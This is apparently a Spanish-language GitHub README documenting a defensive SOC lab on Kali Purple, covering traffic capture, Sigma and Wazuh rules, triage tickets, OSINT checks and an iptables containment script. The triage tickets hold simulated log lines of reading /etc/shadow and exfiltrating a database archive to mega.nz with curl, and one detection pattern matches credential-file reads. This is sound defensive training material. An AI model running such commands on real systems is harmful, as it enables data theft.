<p align="center">
  <img src="./assets/header.svg" alt="Kali-Purple-SOC-Ops - Suite Defensiva SOC L1" width="100%" />
</p>

<p align="center">
  <img src="./assets/divider-text.svg" alt="" width="100%" />
</p>

Continuación operativa de [**Linux-SOC-Labs**](https://github.com/gutierrezsebasg/Linux-SOC-Labs). Documenta el despliegue y operación de la suite defensiva de **Kali Purple** bajo el ciclo **Detect, Protect y Respond** (NIST SP 800-61), con trazabilidad completa del incidente **`INC-2026-1023-01`** desde su escenario SIEM hasta el enriquecimiento OSINT, la contención automatizada y la ingeniería de reglas custom.

**Entorno y herramientas:** `Kali Purple` · `Python` · `Bash` · `Tshark` · `tcpdump` · `Sigma` · `Wazuh SIEM` · `Suricata IDS` · `iptables` · `UFW`

<p align="center">
  <img src="./assets/divider.svg" alt="" width="100%" />
</p>

### Índice de módulos

| Módulo | Contenido | Modalidad |
| :--- | :--- | :--- |
| [**M1**](#m1) | Despliegue, auditoría de binarios y verificación de captura en vivo | `Práctica` |
| [**M2**](#m2) | Captura y análisis de tráfico HTTP en claro (`tcpdump` / `.pcap`) | `Práctica` |
| [**M3**](#m3) | Traducción de regla `Sigma` a `grep` en entorno virtual `venv` | `Práctica` |
| [**M4**](#m4) | Gestión, triaje VP/FP y documentación de 3 tickets L1 | `Tabletop` |
| [**M5**](#m5) | Playbook IR-01 (NIST) y automatización SOAR L1 en Python | `Práctica` |
| [**M6**](#m6) | Escenario SIEM Wazuh (DQL/Lucene) y ticket `INC-2026-1023-01` | `Tabletop` |
| [**M7**](#m7) | Threat Intelligence y enriquecimiento OSINT (`185.220.101.5`) | `Práctica` |
| [**M8**](#m8) | Contención automatizada con Python + `iptables` (`containment.py`) | `Práctica` |
| [**M9**](#m9) | Ingeniería de detección: firmas custom en `Suricata` y `Wazuh` | `Práctica` |
| [**M10**](#m10) | Consolidación, arquitectura integrada y matriz global NIST | `Cierre` |

<p align="center">
  <img src="./assets/divider.svg" alt="" width="100%" />
</p>

<a id="m1"></a>
### `M01` · Despliegue, Auditoría y Verificación del Entorno · `Práctica`

<details open>
<summary><b>Estación L1 operativa: auditoría de 3 herramientas defensivas y captura en vivo validada</b></summary>

#### Descripción
Auditoría de la suite defensiva nativa de **Kali Purple**, resolución de dependencias faltantes (`ufw`) y validación de captura en vivo para habilitar operaciones SOC L1.

#### Comandos utilizados
```bash
# 1. Verificación de binarios defensivos nativos
which tshark tcpdump ufw

# 2. Actualización e instalación fase Protect
sudo apt update && sudo apt install ufw -y

# 3. Validación de captura en vivo
sudo tshark -i any -c 10
```

#### Matriz de herramientas auditadas
| Herramienta | NIST | Estado | Uso en SOC L1 |
| :--- | :---: | :---: | :--- |
| **Tshark** | Detect | `Verificado` | Inspección y filtrado de tráfico `.pcap` |
| **Tcpdump** | Detect | `Verificado` | Captura rápida en interfaces |
| **UFW** | Protect | `Instalado` | Contención por reglas de firewall |

#### Evidencia de análisis
<p align="center">
  <img src="./img/tshark-evidencia.jpg" width="85%" alt="Evidencia Tshark 10 paquetes" />
</p>

> **Validación:** Captura de 10 paquetes con `tshark -i any -c 10`. Timestamp correcto, IP origen `10.0.2.15`, resolución DNS hacia `8.8.8.8` y tráfico TCP `443`. Estación L1 operativa.

</details>

---

<a id="m2"></a>
### `M02` · Análisis de Tráfico de Red · `Práctica`

<details>
<summary><b>Captura lista: 13 paquetes HTTP en <code>.pcap</code> y validación de <code>User-Agent</code> en texto claro</b></summary>

#### Descripción
Captura y análisis de tráfico HTTP con `tcpdump` para trazar una petición web completa y validar la exposición de `User-Agent` en texto claro, generando un `.pcap` como evidencia forense L1.

#### Comandos utilizados
```bash
# 1. Captura y guardado de tráfico HTTP
sudo tcpdump -i eth0 -w captura_modulo2.pcap 'tcp port 80'

# 2. Generación de petición con User-Agent personalizado (segunda pestaña)
curl -A "Nikto-Test-SOC" [http://httpbin.org/get](http://httpbin.org/get)

# 3. Lectura y validación del .pcap
tcpdump -nn -r captura_modulo2.pcap

# 4. Filtrado de paquetes con payload real
tcpdump -nn -r captura_modulo2.pcap 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) != 0)'

# 5. Inspección en claro para validar cabecera
tcpdump -A -nn -r captura_modulo2.pcap 'tcp port 80'
```

#### Secuencia de paquetes y trazabilidad
| Evento / Paquete | Flags | Descripción técnica |
| :--- | :---: | :--- |
| **Inicio de sesión** | `[S]`, `[S.]`, `[.]` | Handshake completo SYN / SYN-ACK / ACK |
| **Petición HTTP** | `[P.]` | Envío `GET` con `User-Agent: Nikto-Test-SOC` en claro |
| **Respuesta** | `[P.] 200 OK` | Servidor responde JSON |
| **Cierre** | `[F.]`, `[.]` | Terminación ordenada TCP |

#### Evidencia de análisis
<p align="center">
  <img src="./img/tcpdump.evidencia.jpg" width="85%" alt="Evidencia tcpdump 13 paquetes" />
</p>

> **Validación:** Archivo `captura_modulo2.pcap` con 13 paquetes validados. Flujo completo capturado y cabecera `Nikto-Test-SOC` verificada con flag `-A` en texto plano.

</details>

---

<a id="m3"></a>
### `M03` · Análisis de Amenazas, Logs y Reglas Defensivas · `Práctica`

<details>
<summary><b>Lab de detección listo: regla <code>Sigma</code> traducida a <code>grep</code> validando 3 comandos de post-explotación</b></summary>

#### Descripción
Creación y traducción de reglas de detección con **Sigma** para estandarizar lógica agnóstica de SIEM. Resolución de dependencias legacy de `sigmatools` (predecesor de `sigma-cli`) aislando el entorno con `venv` y validación del patrón sobre logs en consola.

#### Comandos utilizados
```bash
# 1. Configuración de entorno aislado para sigmatools
python3 -m venv venv
source venv/bin/activate
pip install setuptools sigmatools

# 2. Traducción de regla YAML a patrón ejecutable
sigmac -t grep regla_prueba.yml

# 3. Generación de logs de prueba con actividad normal y maliciosa
echo -e "usuario ejecutando cat /etc/passwd\noperacion normal\nuname -a ejecutado" > tus_logs.txt

# 4. Validación de detección con patrón generado
grep -P -i '^(?:.*.*cat /etc/passwd.*|.*.*uname -a.*|.*.*id.*)' tus_logs.txt
```

#### Regla y patrón generado
| Fase | Artefacto | Detalle |
| :--- | :--- | :--- |
| **Regla origen** | `regla_prueba.yml` | Detección de enumeración/post-explotación (`cat /etc/passwd`, `uname -a`, `id`) |
| **Traducción** | `sigmac -t grep` | Conversión a regex ejecutable en terminal |
| **Patrón final** | `grep -P -i` | `^(?:.*.*cat /etc/passwd.*\|.*.*uname -a.*\|.*.*id.*)` |

#### Evidencia de análisis
<p align="center">
  <img src="./img/evidencia-sigma.jpg" width="85%" alt="Evidencia Sigma a grep" />
</p>

> **Validación:** Entorno virtual activo, conversión exitosa de `regla_prueba.yml` a patrón `grep` y detección exacta de las 2 líneas maliciosas sobre `tus_logs.txt`.

</details>

---

<a id="m4"></a>
### `M04` · Gestión, Triaje y Documentación de Incidentes L1 · `Tabletop`

<details>
<summary><b>Triaje L1 documentado: 3 alertas simuladas clasificadas (2 VP y 1 FP) con criterio de escalamiento a L2</b></summary>

#### Resumen ejecutivo
| Ticket | Severidad | Clasificación | Estado | Acción L1 |
| :--- | :---: | :---: | :---: | :--- |
| **SOC-INC-2026-001** | Crítica | `VP · Verdadero Positivo` | `Cerrado` | Bloqueo de cuenta |
| **SOC-INC-2026-002** | Crítica | `VP · Exfiltración` | `Escalado L2` | Aislamiento + Escalamiento |
| **SOC-INC-2026-003** | Baja | `FP · Legítimo` | `Cerrado` | Cierre sin contención |

#### Ticket #1 · Acceso no autorizado a archivos críticos
**ID:** `SOC-INC-2026-001` · **Fecha:** `2026-10-18T20:15:00Z` · **Host:** `SOC-PC-01`

Usuario `invitado_01` sin privilegios intentó leer `/etc/shadow` vía `sudo cat`.
```text
2026-10-18T20:15:00Z SOC-PC-01 sudo: invitado_01 : TTY=pts/1 ; PWD=/home/invitado_01 ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
```
* **Acción L1:** Bloqueo inmediato de `invitado_01`, revisión de `/etc/sudoers` y notificación a sysadmin.

#### Ticket #2 · Detección y exfiltración de datos (Escalamiento a L2)
**ID:** `SOC-INC-2026-002` · **Fecha:** `2026-10-18T03:30:00Z` · **Host:** `SOC-FINANCE-01`

Actividad fuera de horario: `admin_maint` ejecuta escaneo `nmap` completo y exfiltra `db_finance.zip` hacia `mega.nz` con `curl`.
```text
2026-10-18T03:30:12Z SOC-FINANCE-01 bash_history: admin_maint : COMMAND=nmap -sS -p 1-65535 192.168.1.0/24
2026-10-18T03:32:45Z SOC-FINANCE-01 bash_history: admin_maint : COMMAND=curl -F "file=@/var/backups/db_finance.zip" [https://mega.nz/upload](https://mega.nz/upload)
```
* **Acción L1 → L2:** Aislamiento de red de `SOC-FINANCE-01` para cortar la exfiltración y escalamiento inmediato a L2/IR por exfiltración confirmada y posible movimiento lateral.

#### Ticket #3 · Script de mantenimiento legítimo (Falso Positivo)
**ID:** `SOC-INC-2026-003` · **Fecha:** `2026-10-18T14:15:00Z` · **Severidad:** Baja

Alerta por `actualizar_firmas.ps1` en equipo de marketing, validada en `#it-ops` contra el ticket de cambio autorizado `CR-8492`. Cierre como FP sin contención.

</details>

---

<a id="m5"></a>
### `M05` · Playbooks de Respuesta y Automatización SOAR L1 en Python · `Práctica`

<details>
<summary><b>Playbook IR-01 bajo NIST SP 800-61 y script <code>soar_l1_responder.py</code> para fuerza bruta SSH</b></summary>

#### 1. Playbook IR-01 · Fuerza Bruta SSH
**MITRE ATT&CK:** `T1110 - Brute Force` · **NIST:** `Respond`

| Fase NIST | Acción L1 | Herramienta |
| :--- | :--- | :--- |
| **Preparación** | Auditoría `/var/log/auth.log` + reglas firewall | `auditd`, `ufw` |
| **Detección y Análisis** | Monitoreo de `Failed password` repetitivos | `grep`, `soar_l1_responder.py` |
| **Contención** | Bloqueo de IP origen | `sudo ufw deny from <IP> to any` |
| **Erradicación** | Auditoría de logins exitosos desde IP maliciosa | `auth.log`, `lastlog` |
| **Post-Incidente** | Ticket + actualización de blocklist | Documentación |

#### 2. Automatización en Python (`soar_l1_responder.py`)
Parsea logs mediante regex, evalúa umbral de laboratorio (`UMBRAL_ALERTA = 3`; ajustable a 5–10+ en producción) y propone el comando de mitigación para validación humana L1.

```python
#!/usr/bin/env python3
import re
import os
from collections import Counter

FAILED_AUTH_PATTERN = r"Failed password for .* from (\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})"
UMBRAL_ALERTA = 3  # Umbral reducido para prueba de laboratorio

def analizar_logs(log_path="prueba_log.txt"):
    if not os.path.exists(log_path):
        print(f"[!] Log no encontrado: {log_path}")
        return
    print(f"[*] Leyendo {log_path}...")
    with open(log_path, "r", errors="ignore") as f:
        contenido = f.read()

    ips = re.findall(FAILED_AUTH_PATTERN, contenido)
    conteo = Counter(ips)

    print("\n[+] Resultados del analisis:")
    for ip, cantidad in conteo.items():
        if cantidad >= UMBRAL_ALERTA:
            print(f"    ALERTA: IP sospechosa: {ip} ({cantidad} intentos fallidos)")
            print(f"    [ACCION SOAR L1]: sudo ufw deny from {ip} to any")
        else:
            print(f"    IP en observacion: {ip} ({cantidad} intentos)")

if __name__ == "__main__":
    analizar_logs()
```

#### Evidencia de análisis
<p align="center">
  <img src="./img/evidencia-python.png" width="85%" alt="Evidencia SOAR L1 Python" />
</p>

> **Validación:** Ejecutado sobre `prueba_log.txt`, detectando `192.168.1.105` (3 intentos fallidos) y generando automáticamente la propuesta `ufw deny`.

</details>

---

<a id="m6"></a>
### `M06` · Escenario SIEM (Wazuh) y Gestión de Operaciones · `Tabletop`

<details>
<summary><b>Queries DQL/Lucene de Wazuh para fuerza bruta SSH y documentación del ticket <code>INC-2026-1023-01</code></b></summary>

#### Descripción
Escenario *tabletop* sobre **Wazuh SIEM** traduciendo búsquedas manuales a consultas estructuradas **DQL / Lucene** (`rule.id`, `rule.groups`, `rule.level`, `data.srcip`). Este incidente sirve de hilo conductor para el enriquecimiento real en M7, contención en M8 y reglas custom en M9.

#### Consultas DQL / Lucene en Wazuh Dashboard
```text
# 1. Fuerza bruta SSH detectada por reglas nativas de Wazuh (5712 / 5763)
rule.id: (5712 OR 5763)

# 2. Correlación de alertas SSH de severidad alta y logins exitosos (5715) por IP origen
rule.groups: "sshd" AND data.srcip: "185.220.101.5" AND (rule.level >= 8 OR rule.id: 5715)
```

#### Ticket de Incidente · `INC-2026-1023-01`
| Campo | Detalle |
| :--- | :--- |
| **ID / Fecha** | `INC-2026-1023-01` · `2026-10-23` |
| **Analista / Estado** | `@gutierrezsebasg` (SOC L1) · `Escalado L2` |
| **Severidad / Veredicto** | `ALTA (Nivel 10)` · `VP · Verdadero Positivo` |
| **Reglas Wazuh** | `5712 / 5763` (SSHD brute force) + `5715` (SSHD authentication success) |
| **Activo / Usuario** | `srv-db-prod-01` (`192.168.10.50`) · `root` |
| **IP Origen (IoC)** | `185.220.101.5` (Tor Exit Node validado en M7) |

**Hallazgos del triaje:**
```text
2026-10-23T... srv-db-prod-01 sshd: 24 intentos fallidos en 30s desde 185.220.101.5 (Rule 5712/5763)
2026-10-23T... srv-db-prod-01 sshd: Accepted password for root from 185.220.101.5 (Rule 5715)
OSINT (M7): 185.220.101.5 reportada con 100% de abuso en AbuseIPDB - Tor Exit Node
```

* **Contención y escalamiento:** Bloqueo prioritario de la IP en firewall (ejecutado en M8), cierre de sesión activa de `root`, rotación de credenciales y escalamiento inmediato a L2/IR para análisis forense del servidor.
* **Causa raíz:** Acceso `root` por contraseña expuesto a fuerza bruta SSH sin bloqueo automático ni autenticación por llaves.

</details>

---

<a id="m7"></a>
### `M07` · Threat Intelligence y Enriquecimiento OSINT · `Práctica`

<details>
<summary><b>Enriquecimiento ejecutado: investigación de <code>185.220.101.5</code> por CLI y validación en AbuseIPDB (100% abuso)</b></summary>

#### Descripción
Investigación real por CLI y fuentes abiertas del IoC `185.220.101.5` vinculado al ticket `INC-2026-1023-01` (M6) para validar resolución inversa, organización y reputación antes de contener.

#### Comandos utilizados
```bash
# 1. Resolución DNS inversa por CLI
dig -x 185.220.101.5 +short

# 2. Validación de organización / ISP
whois 185.220.101.5 | grep -i org
```

#### Hallazgos técnicos
| Fuente | Resultado | Qué confirma |
| :--- | :--- | :--- |
| **`dig -x`** | `berlin01.tor-exit.artikel10.org.` | Tráfico originado en un nodo de salida Tor |
| **AbuseIPDB** | Confidence 100% · 5.778 reportes | Historial masivo y activo de abuso |
| **WHOIS / ISP** | `Artikel10 e.V. - Alemania` | Organización operadora de nodos Tor |

#### Evidencia de análisis
<p align="center">
  <img src="./img/evidencia.osint.jpg" width="85%" alt="Evidencia Threat Intel dig + AbuseIPDB" />
</p>

> **Veredicto L1:** `VP · Riesgo Crítico`. Evidencia externa confirmada para justificar el bloqueo perimetral en M8.

</details>

---

<a id="m8"></a>
### `M08` · Automatización de Respuesta y Firewall (`iptables`) · `Práctica`

<details>
<summary><b>Contención operativa: bloqueo de <code>185.220.101.5</code> con Python seguro (<code>subprocess</code> + <code>ipaddress</code>) y auditoría en log</b></summary>

#### Descripción
Contención automatizada de `INC-2026-1023-01` mediante `containment.py` e `iptables`: validación estricta de IP con `ipaddress`, ejecución segura sin shell (`subprocess.run`), control anti-duplicados (`-C`), inserción prioritaria (`-I INPUT 1`) y registro en `incident_response.log`.

#### Script de contención (`containment.py`)
```python
#!/usr/bin/env python3
import sys
import ipaddress
import subprocess
import datetime

LOG_FILE = "incident_response.log"

def bloquear_ip(ip_str: str) -> None:
    # 1. Validación estricta de formato IP (previene inyección de comandos)
    try:
        ip_valida = str(ipaddress.ip_address(ip_str))
    except ValueError:
        print(f"[-] Error: '{ip_str}' no es una dirección IP válida.")
        sys.exit(1)

    print(f"[+] Iniciando protocolo de contención para IP: {ip_valida}")

    # 2. Verificar si la regla ya existe para evitar duplicados
    check = subprocess.run(
        ["sudo", "iptables", "-C", "INPUT", "-s", ip_valida, "-j", "DROP"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    if check.returncode == 0:
        print(f"[!] La IP {ip_valida} ya se encuentra bloqueada en INPUT.")
        return

    # 3. Inserción prioritaria (-I INPUT 1) antes de posibles reglas ACCEPT
    res = subprocess.run(
        ["sudo", "iptables", "-I", "INPUT", "1", "-s", ip_valida, "-j", "DROP"]
    )

    if res.returncode == 0:
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] SUCCESS: IP {ip_valida} bloqueada en Firewall.\n"
        with open(LOG_FILE, "a", encoding="utf-8") as log_file:
            log_file.write(log_entry)
        print(f"[+] Contención ejecutada y registrada en {LOG_FILE}")
    else:
        print("[-] Error al aplicar la regla de contención en iptables.")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Uso: python3 containment.py <IP>")
        sys.exit(1)
    bloquear_ip(sys.argv[1])
```

#### Operaciones validadas
| Paso | Comando | Qué valida |
| :--- | :--- | :--- |
| **Regla manual** | `sudo iptables -I INPUT 1 -s 185.220.101.5 -j DROP` | Creación prioritaria de regla de descarte |
| **Automatización** | `python3 containment.py 185.220.101.5` | Validación de IP, control de duplicados y bloqueo SOAR |
| **Auditoría** | `cat incident_response.log` | Registro con timestamp del bloqueo ejecutado |
| **Verificación** | `sudo iptables -L INPUT --line-numbers` | Listado numerado de reglas activas |
| **Limpieza** | `sudo iptables -D INPUT 1` | Eliminación de regla de prueba tras validar el laboratorio |

#### Evidencia de análisis
<p align="center">
  <img src="./img/evidencia.iptables.jpg" width="85%" alt="Evidencia inicial v1 de contención iptables y containment.py" />
</p>

> **Iteración técnica (v1 → v2):** La captura documenta la prueba inicial (v1), donde el uso de `iptables -A` generó una regla duplicada (`1` y `2` en `--line-numbers`). A partir de ese hallazgo se refactorizó `containment.py` a la v2 actual con `subprocess.run`, validación con `ipaddress`, inserción prioritaria `-I INPUT 1` y chequeo anti-duplicados `-C`.

</details>

---

<a id="m9"></a>
### `M09` · Firmas de Detección Propias (`Suricata` y `Wazuh`) · `Práctica`

<details>
<summary><b>Ingeniería de detección: firma de red <code>sid:1000001</code> en Suricata y regla XML <code>id:100100</code> en Wazuh</b></summary>

#### 1. Firma custom de red (`Suricata`)
Alerta conexiones TCP salientes desde la red interna hacia el nodo Tor malicioso validado en M7/M8:

```text
alert tcp any any -> 185.220.101.5 any (msg:"[SOC-L1] Custom - Trafico hacia Tor Exit malicioso INC-2026-1023-01"; flow:to_server; classtype:trojan-activity; sid:1000001; rev:1;)
```

```bash
sudo nano /etc/suricata/rules/custom_rules.rules
sudo suricata -T -c /etc/suricata/suricata.yaml
sudo systemctl restart suricata
```

#### 2. Regla custom de SIEM (`Wazuh`)
Ingesta de `incident_response.log` mediante `<localfile>` (`<log_format>syslog</log_format>`) en `/var/ossec/etc/ossec.conf` y regla personalizada en `/var/ossec/etc/rules/wazuh_custom_rules.xml`:

```xml
<group name="soc_custom_rules,">
  <rule id="100100" level="10">
    <match>SUCCESS: IP</match>
    <regex type="pcre2">SUCCESS: IP \d+\.\d+\.\d+\.\d+ bloqueada</regex>
    <description>ALERTA SOC L1: Contencion automatizada ejecutada en firewall - INC-2026-1023-01</description>
  </rule>
</group>
```

```bash
sudo /var/ossec/bin/wazuh-logtest
# Entrada de prueba: [2026-10-28 20:08:51] SUCCESS: IP 185.220.101.5 bloqueada en Firewall.
sudo systemctl restart wazuh-manager
```

#### Evidencia de análisis
<p align="center">
  <img src="./img/regla.custom.evidencia.jpg" width="85%" alt="Evidencia inicial de reglas custom Suricata y Wazuh" />
</p>

> **Iteración técnica (v1 → v2):** En la primera versión se había incluido `<if_sid>550</if_sid>`, que en Wazuh corresponde a integridad de archivos (FIM/Syscheck) y no a logs de texto plano. Al auditarlo se corrigió a la v2 actual usando `<match>` y `<regex type="pcre2">` para generalizar la detección de cualquier IP bloqueada por `containment.py`.

</details>

---

<a id="m10"></a>
### `M10` · Consolidación y Arquitectura Integrada · `Cierre`

<details>
<summary><b>Suite defensiva cerrada: arquitectura Detect/Respond/Protect y trazabilidad del <code>INC-2026-1023-01</code></b></summary>

#### Arquitectura defensiva integrada
```text
[ Trafico / Red ] ---> [ Tshark / Tcpdump / Suricata ] ---> [ Deteccion Perimetral (sid:1000001) ]
                                                            |
                                                            v
[ Servidor / Host ] --> [ auth.log / Firewall / incident_response.log ] --> [ Wazuh SIEM (5712/5763 / id 100100) ]
                                                            |
                                                            v
[ Enriquecimiento ] -> [ Threat Intel dig -x / OSINT AbuseIPDB ] -> [ SOAR L1 containment.py ]
                                                            |
                                                            v
[ Contencion L1 ] ---> [ Iptables -I INPUT 1 DROP 185.220.101.5 ] -> [ Log Auditoria (incident_response.log) ]
```

#### Matriz global de competencias (NIST)
| Dominio NIST | Herramientas | Módulos | Resultado operativo |
| :--- | :--- | :--- | :--- |
| **Detect** | `Tshark`, `tcpdump`, `Sigma`, `Wazuh`, `Suricata` | M1, M2, M3, M6, M9 | Captura `.pcap`, regla Sigma a `grep`, queries DQL (`5712/5763/5715`), firmas custom (`sid:1000001`, `id:100100`) |
| **Respond** | `Python SOAR`, `dig`, `OSINT` | M4, M5, M7, M8 | Triaje L1 (3 tickets), playbook SSH, enriquecimiento real de `185.220.101.5`, automatización `containment.py` |
| **Protect** | `UFW`, `iptables` | M1, M8 | Contención prioritaria `iptables -I INPUT 1 -s <IP> -j DROP` con validación y log auditable |

#### Estructura del repositorio
```text
./assets/
  header.svg
  divider.svg
  divider-text.svg
./img/
  tshark-evidencia.jpg
  tcpdump.evidencia.jpg
  evidencia-sigma.jpg
  evidencia-python.png
  evidencia.osint.jpg
  evidencia.iptables.jpg
  regla.custom.evidencia.jpg
./Modulo5/
  prueba_log.txt
  soar_l1_responder.py
./Modulo8/
  containment.py
  incident_response.log
```

</details>

<p align="center">
  <img src="./assets/divider.svg" alt="" width="100%" />
</p>

**Base técnica previa →** [**Linux-SOC-Labs**](https://github.com/gutierrezsebasg/Linux-SOC-Labs) · **Volver al perfil →** [**@gutierrezsebasg**](https://github.com/gutierrezsebasg)
